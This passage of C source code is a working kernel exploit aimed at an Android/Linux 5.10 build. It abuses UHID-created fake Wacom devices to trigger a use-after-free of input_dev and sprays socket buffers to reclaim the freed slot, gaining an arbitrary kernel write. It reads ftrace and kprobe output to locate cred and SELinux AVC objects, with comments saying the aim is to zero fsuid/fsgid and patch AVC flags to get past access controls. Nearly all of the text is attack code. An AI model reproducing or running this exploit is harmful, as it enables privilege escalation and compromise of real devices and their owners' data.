                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += TR_PAGE)
        p[i] = 1;
    munmap(p, n);
}

static int trace_prepare(void) {
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kmem_cache_alloc\n");
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kmalloc\n");
    if (trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
                 "enable_event:kmem:kmem_cache_alloc\n") != 0)
        return -1;
    /* kmem:kmalloc is mandatory too: it carries the cred/blob records,
     * the touch input_dev allocation, and the spray allocation. */
    if (trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
                 "enable_event:kmem:kmalloc\n") != 0)
        return -1;
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    trace_kick();
    sleep_us_exact(30000);  /* sesame's 30 ms discovery settle */
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    return 0;
}

static unsigned trace_u32(const unsigned char *b, size_t o) {
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long trace_u64(const unsigned char *b, size_t o) {
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

/*
 * Scan the raw per-CPU ring for kmem_cache_alloc records whose common_pid
 * matches and whose bytes_req/call_site identify prepare_creds' cred_jar
 * allocation.  The last such record is the cred the exec committed.
 */
static int g_tr_pidhit, g_tr_reqhit, g_tr_sitehit;
static unsigned long long g_tr_ptrs[8];
static int g_tr_npts;
/* cred -> lsm_cred_alloc blob pairs, in allocation order.  The blob is a
 * kzalloc(24|32) right after the cred_jar alloc in prepare_creds(). */
static unsigned long long g_pair_cred[8], g_pair_blob[8];
static int g_npairs;
static unsigned long long trace_cred_ptr(const unsigned char *b, size_t n,
                                         int pid) {
    unsigned long long last = 0, pending = 0;
    g_tr_pidhit = g_tr_reqhit = g_tr_sitehit = 0;
    g_tr_npts = 0;
    g_npairs = 0;
    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;
            if (tl == 29) {
                if (!td || o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                if (o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + (size_t)tl * 4;
                data = 1;
            }
            if (total < 4 || total > end - o)
                break;
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 41 <= end &&
                (int)trace_u32(b, p + 4) == pid) {
                unsigned long long site = trace_u64(b, p + 8);
                unsigned long long ptr = trace_u64(b, p + 16);
                unsigned long long req = trace_u64(b, p + 24);
                g_tr_pidhit++;
                if (req == CRED_REQ) {
                    g_tr_reqhit++;
                    if (getenv("CHAIN_DEBUG") && g_tr_reqhit <= 12)
                        fprintf(stderr, "[t] req=0xa8 site=%#llx ptr=%#llx\n",
                                site, ptr);
                }
                if ((site & 0x1fffff) == CRED_SITE_LOW21)
                    g_tr_sitehit++;
                if (req == CRED_REQ &&
                    (site & 0x1fffff) == CRED_SITE_LOW21) {
                    last = ptr;
                    pending = ptr;
                    int dup = 0;
                    for (int k = 0; k < g_tr_npts; k++)
                        if (g_tr_ptrs[k] == ptr)
                            dup = 1;
                    if (!dup && g_tr_npts < 8)
                        g_tr_ptrs[g_tr_npts++] = ptr;
                } else if (pending &&
                           req >= BLOB_REQ_MIN && req <= BLOB_REQ_MAX &&
                           (site & 0x1fffff) == BLOB_SITE_LOW21) {
                    int _dup = 0;
                    for (int _k = 0; _k < g_npairs; _k++) {
                        if (g_pair_cred[_k] == pending) { _dup = 1; break; }
                    }
                    if (!_dup && g_npairs < 8) {
                        g_pair_cred[g_npairs] = pending;
                        g_pair_blob[g_npairs] = ptr;
                        g_npairs++;
                    }
                    pending = 0;
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return last;
}

/* avc_alloc_node's kmem_cache_alloc call returns at ...88c44e0, so
 * the call-site low21 is 0xc44e0.  A hit gives the freshly allocated
 * avc_node whose ae.avd.flags byte is patched at node+0x1c. */
#define AVC_SITE_LOW21 0xc44e0UL

#define AVC_MAX_CAND 8

static int trace_avc_ptrs(const unsigned char *b, size_t n, int pid,
                          unsigned long long *out, int max) {
    int nseen = 0;

    if (max <= 0)
        return 0;
    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;
            if (tl == 29) {
                if (!td || o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                if (o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + (size_t)tl * 4;
                data = 1;
            }
            if (total < 4 || total > end - o)
                break;
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 41 <= end) {
                if ((int)trace_u32(b, p + 4) == pid) {
                    unsigned long long site = trace_u64(b, p + 8);
                    unsigned long long ptr = trace_u64(b, p + 16);

                    if ((site & 0x1fffff) == AVC_SITE_LOW21 && ptr) {
                        int dup = 0;

                        for (int k = 0; k < nseen; k++)
                            if (out[k] == ptr) {
                                dup = 1;
                                break;
                            }
                        if (!dup) {
                            if (nseen == max) {
                                memmove(out, out + 1,
                                        (size_t)(max - 1) * sizeof(out[0]));
                                nseen--;
                            }
                            out[nseen++] = ptr;
                        }
                    }
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return nseen;
}

static long trace_read_cpu(int cpu, unsigned char *buf, size_t cap) {
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap) {
        ssize_t n = read(fd, buf + tot, cap - tot);
        if (n < 0 && errno == EINTR)
            continue;
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
            break;
        if (n <= 0)
            break;
        tot += (size_t)n;
    }
    close(fd);
    return (long)tot;
}

/* The 4th field of the Uid: line in /proc/self/status is the fsuid. */
static unsigned child_fsuid(void) {
    char sb[2048];
    int f = open("/proc/self/status", O_RDONLY);
    unsigned a = 0, b = 0, c = 0, d = 0;

    if (f < 0)
        return 0xffffffffu;
    {
        int n = (int)read(f, sb, sizeof(sb) - 1);

        close(f);
        if (n <= 0)
            return 0xffffffffu;
        sb[n] = 0;
    }
    {
        char *p = strstr(sb, "\nUid:");

        if (!p)
            return 0xffffffffu;
        if (sscanf(p + 1, "Uid:\t%u\t%u\t%u\t%u", &a, &b, &c, &d) < 4)
            return 0xffffffffu;
    }
    return d;
}

static int selinux_enforce_now(void) {
    char b[8];
    int f = open("/sys/fs/selinux/enforce", O_RDONLY);
    int n;

    if (f < 0)
        return -1;
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return -1;
    b[n] = 0;
    return atoi(b);
}

/*
 * The reclaimed 2k input_dev carries its own vals pointer in the spray
 * payload, so the pad MUTE report's input_handle_event() performs
 *   dev->vals[dev->num_vals++] = {EV_SW, SW_MUTE_DEVICE, 0}
 * with a fully controlled vals pointer: a fixed 8-byte write at an
 * arbitrary kernel address, with no indirect call (so classic CFI never
 * runs).  The pad descriptor maps the touch switch to TOUCHONOFF, so the
 * stored value is 0 and the word is 05 00 0e 00 00 00 00 00.
 *
 * With syn_zero the sw[] state bit is left clear: the switch event is
 * dropped and input_sync()'s EV_SYN/SYN_REPORT appends input_value(0,0,0)
 * instead -- eight clean zero bytes at the same target.
 */
static void build_direct_uaf(unsigned char *buf, size_t len,
                             unsigned long long vals_target, int syn_zero) {
    /* input_event() gates on dev->evbit: the SYN zero store needs EV_SYN
     * (bit0) to be accepted, while the switch-word path stays exactly as
     * before (no SYN store). */
    unsigned long long evbit = syn_zero ? 0x21ULL : 0x20ULL;
    unsigned long long swbit = 1UL << 14;     /* SW_MUTE_DEVICE */
    unsigned long long sw_state = 1UL << 14;  /* state change 1 -> 0 */
    unsigned num_vals = 0;
    unsigned max_vals = 0x1000;               /* no flush */

    memset(buf, 0, len);
    memcpy(buf + DEV_EVBIT, &evbit, 8);
    memcpy(buf + DEV_SWBIT, &swbit, 8);
    /* input_dev+0x1d0 is the inline sw[] state bitmap (measured from
     * input_handle_event: EV_SW loads swbit at +0xc8 and sw at +0x1d0).
     * The TOUCHONOFF pad report carries value 0.  With the state
     * asserted the switch itself is stored (fixed word); with the state
     * left clear the switch is dropped and input_sync's EV_SYN stores
     * eight zero bytes at vals[0] instead.  event@0x1f0 and grab@0x1f8
     * stay 0. */
    if (!syn_zero)
        memcpy(buf + 0x1d0, &sw_state, 8);
    memcpy(buf + DEV_NUM_VALS, &num_vals, 4);
    memcpy(buf + DEV_MAX_VALS, &max_vals, 4);
    memcpy(buf + DEV_VALS, &vals_target, 8);
}

/* Timestamp of the last completed UHID input report (the write trigger)
 * so the AVC loop can report real elapsed milliseconds. */
static long g_uaf_trigger_ts_ms;

static void sleep_ms_exact(long ms) {
    if (ms <= 0)
        return;
    struct timespec ts;

    ts.tv_sec = ms / 1000;
    ts.tv_nsec = (ms % 1000) * 1000000L;
    while (nanosleep(&ts, &ts) != 0) {
        if (errno != EINTR) {
            perror("nanosleep");
            return;
        }
    }
}

#define TRACE_TOUCH_SITE_LOW21 0x1619e0UL
#define TRACE_TOUCH_REQ 0x630ULL
#define TRACE_SPRAY_REQ 2048ULL
/* __alloc_skb passes its own caller (_RET_IP_) as
 * __kmalloc_track_caller's call_site.  The AF_UNIX stream spray reaches it
 * through alloc_skb_with_frags, whose bl __alloc_skb return address is
 * 0xffffffc0092d9730 (low21 0xd9730). */
#define TRACE_SPRAY_SITE_LOW21 0xd9730UL

#define AVC_PROBE_COMM "davcchk"
#define AVC_TARGET_TCLASS 1u
#define AVC_TARGET_REQ 128u
#define AVC_PROBE_MAP_MAX 32

struct avc_probe_ent {
    uint32_t ssid;
    uint32_t tsid;
    uint32_t tclass;
    unsigned long long node;
};

static int trace_nr_cpus(void) {
    long n = sysconf(_SC_NPROCESSORS_CONF);

    if (n < 1)
        return 8;
    if (n > CPU_SETSIZE)
        n = CPU_SETSIZE;
    return (int)n;
}

static int trace_touch_candidates(const unsigned char *b, size_t n,
                                  unsigned long long *out, int max) {
    int nseen = 0;

    if (max <= 0)
        return 0;
    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;

            if (tl == 29) {
                if (!td || o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                if (o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + (size_t)tl * 4;
                data = 1;
            }
            if (total < 4 || total > end - o)
                break;
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 41 <= end) {
                unsigned long long site = trace_u64(b, p + 8);
                unsigned long long ptr = trace_u64(b, p + 16);
                unsigned long long req = trace_u64(b, p + 24);

                if ((site & 0x1fffff) == TRACE_TOUCH_SITE_LOW21 &&
                    req == TRACE_TOUCH_REQ && ptr &&
                    (ptr >> 48) == 0xffffULL) {
                    int dup = 0;

                    for (int k = 0; k < nseen; k++)
                        if (out[k] == ptr) {
                            dup = 1;
                            break;
                        }
                    if (!dup && nseen < max)
                        out[nseen++] = ptr;
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return nseen;
}

static long g_spray_pid_n, g_spray_ptr_n, g_spray_req_n, g_spray_site_n;
static unsigned long long g_spray_bytes;
static unsigned long long g_spray_site_sample;
static unsigned long g_spray_site_low_sample;
static unsigned long long g_spray_ptr_req_sample;
static unsigned long long g_spray_ptr_site_sample;
static unsigned long g_spray_ptr_low_sample;

static int trace_spray_verified(const unsigned char *b, size_t n,
                                int pid, unsigned long long want_ptr) {
    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;

            if (tl == 29) {
                if (!td || o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                if (o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + (size_t)tl * 4;
                data = 1;
            }
            if (total < 4 || total > end - o)
                break;
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 41 <= end &&
                (int)trace_u32(b, p + 4) == pid) {
                unsigned long long site = trace_u64(b, p + 8);
                unsigned long long ptr = trace_u64(b, p + 16);
                unsigned long long req = trace_u64(b, p + 24);
                unsigned long low = site & 0x1fffff;

                g_spray_pid_n++;
                if (ptr == want_ptr) {
                    g_spray_ptr_n++;
                    g_spray_ptr_req_sample = req;
                    g_spray_ptr_site_sample = site;
                    g_spray_ptr_low_sample = low;
                    if (req == TRACE_SPRAY_REQ) {
                        g_spray_req_n++;
                        g_spray_site_sample = site;
                        g_spray_site_low_sample = low;
                        if (low == TRACE_SPRAY_SITE_LOW21) {
                            g_spray_site_n++;
                            return 1;
                        }
                    }
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return 0;
}

static int trace_spray_scan_fd(int fd, unsigned char *tb, size_t cap,
                               int pid, unsigned long long want_ptr) {
    size_t tot = 0;

    while (tot < cap) {
        ssize_t n = read(fd, tb + tot, cap - tot);

        if (n < 0 && errno == EINTR)
            continue;
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
            break;
        if (n <= 0)
            break;
        tot += (size_t)n;
    }
    if (tot > 0) {
        g_spray_bytes += (unsigned long long)tot;
        return trace_spray_verified(tb, tot, pid, want_ptr);
    }
    return 0;
}

/* AVC-only variant of spray_spread(): poll and consume the capture CPU's
 * already-open trace_pipe_raw after every chunk so the per-CPU ring cannot
 * wrap and overwrite the reclaim record before it is verified.  Keeping the
 * fd open avoids allocating trace iterator objects while the freed input_dev
 * slot is waiting to be reclaimed.  Timing uses the same absolute chunk
 * schedule as spray_spread(). */
static int avc_spray_spread_verified(int fd, int pid,
                                     unsigned long long want_ptr,
                                     long n, long ms,
                                     const unsigned char *buf,
                                     unsigned char *tb, size_t cap,
                                     int *matched) {
    const long chunk = 384;
    long chunks = (n + chunk - 1) / chunk;
    long long start_us, total_us;

    if (n <= 0)
        return 0;
    if (ms < 1)
        ms = 1;
    start_us = now_us_mono();
    total_us = (long long)ms * 1000LL;
    for (long c = 0; c < chunks; c++) {
        long k = (c == chunks - 1) ? n - chunk * (chunks - 1) : chunk;

        if (c > 0) {
            long long due = start_us + total_us * c / (chunks - 1);

            sleep_until_us(due);
        }
        if (k > 0 && spray_fire(k, buf) < 0)
            return -1;
        if (!*matched &&
            trace_spray_scan_fd(fd, tb, cap, pid, want_ptr))
            *matched = 1;
    }
    return 0;
}

static int avc_trace_write(const char *path, const char *s, int append) {
    int flags = O_WRONLY | O_CLOEXEC | (append ? O_APPEND : O_TRUNC);
    size_t len = strlen(s);
    int fd = open(path, flags);
    ssize_t n;
    int e;

    if (fd < 0)
        return -1;
    n = write(fd, s, len);
    e = errno;
    if (close(fd) != 0 && n == (ssize_t)len) {
        n = -1;
        e = errno;
    }
    errno = e;
    return n == (ssize_t)len ? 0 : -1;
}

static int avc_probe_del(const char *cmd) {
    if (avc_trace_write(TR_PATH "/kprobe_events", cmd, 1) == 0)
        return 0;
    if (errno == ENOENT || errno == EINVAL)
        return 0;
    return -1;
}

static int avc_probes_setup(void) {
    if (avc_probe_del("-:irq/davcins\n") != 0 ||
        avc_probe_del("-:irq/davcnod\n") != 0 ||
        avc_probe_del("-:irq/davcden\n") != 0) {
        fprintf(stderr, "[-] avc: removing stale probes failed errno=%d\n",
                errno);
        goto fail;
    }
    if (avc_trace_write(TR_PATH "/events/irq/enable", "0\n", 0) != 0) {
        fprintf(stderr, "[-] avc: irq event disable failed errno=%d\n",
                errno);
        goto fail;
    }
    if (avc_trace_write(TR_PATH "/kprobe_events",
            "p:irq/davcins avc_insert ssid=$arg2:u32 tsid=$arg3:u32 "
            "tclass=$arg4:u32 comm=$comm:string\n", 1) != 0) {
        fprintf(stderr, "[-] avc: davcins probe write failed errno=%d\n",
                errno);
        goto fail;
    }
    if (avc_trace_write(TR_PATH "/kprobe_events",
            "r:irq/davcnod avc_alloc_node node=$retval:x64 "
            "comm=$comm:string\n", 1) != 0) {
        fprintf(stderr, "[-] avc: davcnod probe write failed errno=%d\n",
                errno);
        goto fail;
    }
    if (avc_trace_write(TR_PATH "/kprobe_events",
            "p:irq/davcden avc_denied ssid=$arg2:u32 tsid=$arg3:u32 "
            "tclass=$arg4:u32 req=$arg5:u32 comm=$comm:string\n", 1) != 0) {
        fprintf(stderr, "[-] avc: davcden probe write failed errno=%d\n",
                errno);
        goto fail;
    }
    if (avc_trace_write(TR_PATH "/events/irq/enable", "1\n", 0) != 0) {
        fprintf(stderr, "[-] avc: irq event enable failed errno=%d\n", errno);
        goto fail;
    }
    {
        int fd = open(TR_PATH "/trace", O_RDONLY | O_CLOEXEC);
        char tmp[256];
        ssize_t n;

        if (fd < 0) {
            fprintf(stderr, "[-] avc: /trace open failed errno=%d\n", errno);
            goto fail;
        }
        n = read(fd, tmp, sizeof(tmp));
        if (n < 0 && errno != EAGAIN && errno != EWOULDBLOCK) {
            fprintf(stderr, "[-] avc: /trace read failed errno=%d\n", errno);
            (void)close(fd);
            goto fail;
        }
        (void)close(fd);
    }
    return 0;
fail:
    (void)avc_trace_write(TR_PATH "/events/irq/enable", "0\n", 0);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcins\n", 1);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcnod\n", 1);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcden\n", 1);
    return -1;
}

static void avc_probes_cleanup(void) {
    (void)avc_trace_write(TR_PATH "/events/irq/enable", "0\n", 0);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcins\n", 1);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcnod\n", 1);
    (void)avc_trace_write(TR_PATH "/kprobe_events", "-:irq/davcden\n", 1);
}

static int avc_line_comm(const char *line, char *out, size_t cap) {
    const char *p = strstr(line, "comm=\"");
    const char *q;
    size_t len;

    if (!p || cap == 0)
        return -1;
    p += 6;
    q = strchr(p, '"');
    if (!q)
        return -1;
    len = (size_t)(q - p);
    if (len >= cap)
        len = cap - 1;
    memcpy(out, p, len);
    out[len] = 0;
    return 0;
}

static int avc_line_u64(const char *line, const char *key,
                        unsigned long long *out) {
    const char *p = strstr(line, key);
    char *end = NULL;
    unsigned long long v;

    if (!p)
        return -1;
    p += strlen(key);
    errno = 0;
    v = strtoull(p, &end, 0);
    if (errno != 0 || end == p)
        return -1;
    *out = v;
    return 0;
}

static int avc_text_target_nodes(const char *comm_tag,
                                 unsigned long long *out, int max) {
    char line[1024];
    char comm[32];
    struct avc_probe_ent map[AVC_PROBE_MAP_MAX];
    int nmap = 0, nout = 0;
    int have_pending = 0;
    uint32_t pssid = 0, ptsid = 0, ptclass = 0;
    FILE *f;

    if (max <= 0)
        return 0;
    memset(map, 0, sizeof(map));
    f = fopen(TR_PATH "/trace", "r");
    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f)) {
        unsigned long long a, b, c, v;

        if (avc_line_comm(line, comm, sizeof(comm)) != 0 ||
            strcmp(comm, comm_tag) != 0)
            continue;
        if (strstr(line, "davcins:")) {
            if (avc_line_u64(line, "ssid=", &a) != 0 ||
                avc_line_u64(line, "tsid=", &b) != 0 ||
                avc_line_u64(line, "tclass=", &c) != 0)
                continue;
            have_pending = 1;
            pssid = (uint32_t)a;
            ptsid = (uint32_t)b;
            ptclass = (uint32_t)c;
        } else if (strstr(line, "davcnod:")) {
            if (!have_pending)
                continue;
            if (avc_line_u64(line, "node=", &v) != 0 || !v) {
                have_pending = 0;
                continue;
            }
            if (nmap == AVC_PROBE_MAP_MAX) {
                memmove(map, map + 1,
                        (AVC_PROBE_MAP_MAX - 1) * sizeof(map[0]));
                nmap--;
            }
            map[nmap].ssid = pssid;
            map[nmap].tsid = ptsid;
            map[nmap].tclass = ptclass;
            map[nmap].node = v;
            nmap++;
            have_pending = 0;
        } else if (strstr(line, "davcden:")) {
            if (avc_line_u64(line, "ssid=", &a) != 0 ||
                avc_line_u64(line, "tsid=", &b) != 0 ||
                avc_line_u64(line, "tclass=", &c) != 0 ||
                avc_line_u64(line, "req=", &v) != 0)
                continue;
            if ((uint32_t)c != AVC_TARGET_TCLASS ||
                (uint32_t)v != AVC_TARGET_REQ)
                continue;
            for (int i = nmap - 1; i >= 0; i--) {
                if (map[i].ssid == (uint32_t)a &&
                    map[i].tsid == (uint32_t)b &&
                    map[i].tclass == (uint32_t)c) {
                    unsigned long long node = map[i].node;
                    int dup = 0;

                    for (int k = 0; k < nout; k++)
                        if (out[k] == node) {
                            dup = 1;
                            break;
                        }
                    if (!dup && nout < max)
                        out[nout++] = node;
                    break;
                }
            }
        }
    }
    if (ferror(f)) {
        (void)fclose(f);
        return -1;
    }
    if (fclose(f) != 0)
        return -1;
    return nout;
}

static int avc_filter_raw_nodes(const unsigned long long *raw, int nraw,
                                const unsigned long long *verified, int nver,
                                unsigned long long *out, int max) {
    int nout = 0;

    if (max <= 0)
        return 0;
    for (int i = 0; i < nraw; i++) {
        int ok = 0, dup = 0;

        if (!raw[i])
            continue;
        for (int j = 0; j < nver; j++)
            if (raw[i] == verified[j]) {
                ok = 1;
                break;
            }
        if (!ok)
            continue;
        for (int k = 0; k < nout; k++)
            if (out[k] == raw[i]) {
                dup = 1;
                break;
            }
        if (!dup && nout < max)
            out[nout++] = raw[i];
    }
    return nout;
}

static int direct_uaf_write_ex(unsigned long long target, long spray_n,
                               long spread_ms, int syn_zero) {
    unsigned char *spray_buf = malloc(SPRAY_LEN);
    int fd_t = -1, fd_p = -1;
    int rc = -1;
    cpu_set_t saved_aff;
    int pinned = 0;

    if (!spray_buf)
        return -1;
    fd_t = uhid_open();
    fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0)
        goto out;
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0 ||
        uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0)
        goto out;
    {
        long t0 = now_ms();

        pump_until_start(fd_t, t0 + 1500);
        pump_until_start(fd_p, t0 + 1500);
    }
    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);
    if (sched_getaffinity(0, sizeof(saved_aff), &saved_aff) < 0) {
        perror("sched_getaffinity");
        goto out;
    }
    {
        int cpu = sched_getcpu();

        if (cpu < 0 || cpu >= CPU_SETSIZE ||
            !CPU_ISSET(cpu, &saved_aff)) {
            for (cpu = 0; cpu < CPU_SETSIZE; cpu++)
                if (CPU_ISSET(cpu, &saved_aff))
                    break;
        }
        if (cpu >= CPU_SETSIZE) {
            fprintf(stderr, "[-] direct_uaf: empty CPU affinity mask\n");
            goto out;
        }
        pinned = 1;  /* any attempted pin is undone at out */
        if (pin_cpu_preferred(cpu, &saved_aff, "uaf") < 0)
            goto out;
    }
    /* Drain previous skbs while pinned, free the target on the verified
     * CPU, then restore the caller's mask before spraying: spray_fire()
     * distributes allocations over CPUs in the current affinity mask, so
     * leaving the single-CPU pin active would confine the reclaim spray
     * to one CPU and could miss the freed slot. */
    spray_drain();
    uhid_destroy(fd_t);
    (void)sched_setaffinity(0, sizeof(saved_aff), &saved_aff);
    pinned = 0;
    if (spray_spread(spray_n, spread_ms, spray_buf) < 0)
        goto out;
    {
        unsigned char rep[2] = { 0x02, 0x02 }; /* MUTE_DEVICE=1 */

        if (uhid_input_raw(fd_p, rep, sizeof(rep)) < 0)
            goto out;
        g_uaf_trigger_ts_ms = now_ms();
    }
    /* diting 5.10.246 uhid_char_write calls hid_input_report()
     * synchronously (vmlinux disassembly), so the vals[] store has landed
     * before write() returns.  Keep one short sesame-style guard instead
     * of the old fixed 150 ms sleep before teardown. */
    sleep_ms_exact(UAF_TRIGGER_GUARD_MS);
    rc = 0;
out:
    if (pinned)
        (void)sched_setaffinity(0, sizeof(saved_aff), &saved_aff);
    if (fd_p >= 0) {
        uhid_destroy(fd_p);
        close(fd_p);
    }
    if (fd_t >= 0) {
        uhid_destroy(fd_t);
        close(fd_t);
    }
    free(spray_buf);
    return rc;
}

static int direct_uaf_write(unsigned long long target, long spray_n,
                            long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 0);
}

/* Eight clean zero bytes at `target`: the switch event is dropped (its
 * state bit is left clear) and input_sync stores EV_SYN{0,0,0} at
 * vals[0].  Used to zero cred->fsuid/fsgid (+0x1c) so root-owned files
 * pass the DAC owner check without CAP_DAC_OVERRIDE. */
static int direct_uaf_write_syn(unsigned long long target, long spray_n,
                                long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 1);
}

static int avc_direct_uaf_write_verified_ex(unsigned long long target,
                                               long spray_n, long spread_ms,
                                               int syn_zero) {
    unsigned char *spray_buf = malloc(SPRAY_LEN);
    unsigned char *tb = NULL;
    int fd_t = -1, fd_p = -1;
    int rc = -1;
    cpu_set_t saved_aff;
    int pinned = 0, trace_active = 0, trace_fd = -1;
    unsigned long long touch_ptr = 0;
    unsigned long long touch_cands[3];
    int touch_cpu = -1, touch_count = 0, touch_ambig = 0;

    if (!spray_buf)
        return -1;
    tb = malloc(TRACE_BUF_BYTES);
    if (!tb)
        goto out;
    fd_t = uhid_open();
    fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0)
        goto out;
    /* Create and start the pad outside the touch capture window: both
     * devices allocate an input_dev through the same call site and size,
     * so the pad would otherwise compete with the touch candidate. */
    if (uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0)
        goto out;
    if (!pump_until_start(fd_p, now_ms() + 1500)) {
        fprintf(stderr, "[-] direct_uaf: pad did not start\n");
        goto out;
    }
    /* Capture the touch device's input_dev allocations from kmem:kmalloc on
     * all CPUs.  No PID filter: uhid_device_add_worker runs asynchronously
     * in a worker.  wacom_parse_and_register calls
     * devm_input_allocate_device three times unconditionally in order
     * pen, touch, pad, all with the same input_allocate_device kmalloc
     * call site low21 0x1619e0 and bytes_req 0x630.  Require exactly those
     * three ordered unique canonical candidates on one CPU; anything else
     * (missing, extra noise, split across CPUs) fails closed. */
    if (trace_wr(TR_PATH "/tracing_on", "0") != 0) {
        fprintf(stderr, "[-] direct_uaf: trace off failed\n");
        goto out;
    }
    trace_reset();
    sleep_ms_exact(1);
    if (trace_wr(TR_PATH "/tracing_on", "1") != 0) {
        fprintf(stderr, "[-] direct_uaf: touch trace on failed\n");
        goto out;
    }
    trace_active = 1;
    sleep_ms_exact(1);
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0)
        goto out;
    if (!pump_until_start(fd_t, now_ms() + 1500)) {
        fprintf(stderr, "[-] direct_uaf: touch did not start\n");
        goto out;
    }
    sleep_ms_exact(1);
    if (trace_wr(TR_PATH "/tracing_on", "0") != 0) {
        fprintf(stderr, "[-] direct_uaf: touch trace off failed\n");
        goto out;
    }
    trace_active = 0;
    sleep_ms_exact(1);
    memset(touch_cands, 0, sizeof(touch_cands));
    for (int c = 0; c < trace_nr_cpus(); c++) {
        long tn = trace_read_cpu(c, tb, TRACE_BUF_BYTES);
        unsigned long long found[8];
        int fn;

        if (tn <= 0)
            continue;
        fn = trace_touch_candidates(tb, (size_t)tn, found, 8);
        if (fn <= 0)
            continue;
        if (touch_cpu >= 0 && touch_cpu != c) {
            touch_ambig = 1;
            break;
        }
        touch_cpu = c;
        for (int k = 0; k < fn; k++) {
            if (touch_count >= 3) {
                touch_ambig = 1;
                break;
            }
            touch_cands[touch_count++] = found[k];
        }
        if (touch_ambig)
            break;
    }
    if (touch_ambig || touch_cpu < 0 || touch_count != 3) {
        fprintf(stderr,
                "[-] direct_uaf: touch input_dev candidates=%d%s "
                "(expected 3 ordered wacom input_devs)\n",
                touch_count, touch_ambig ? " (ambiguous)" : "");
        goto out;
    }
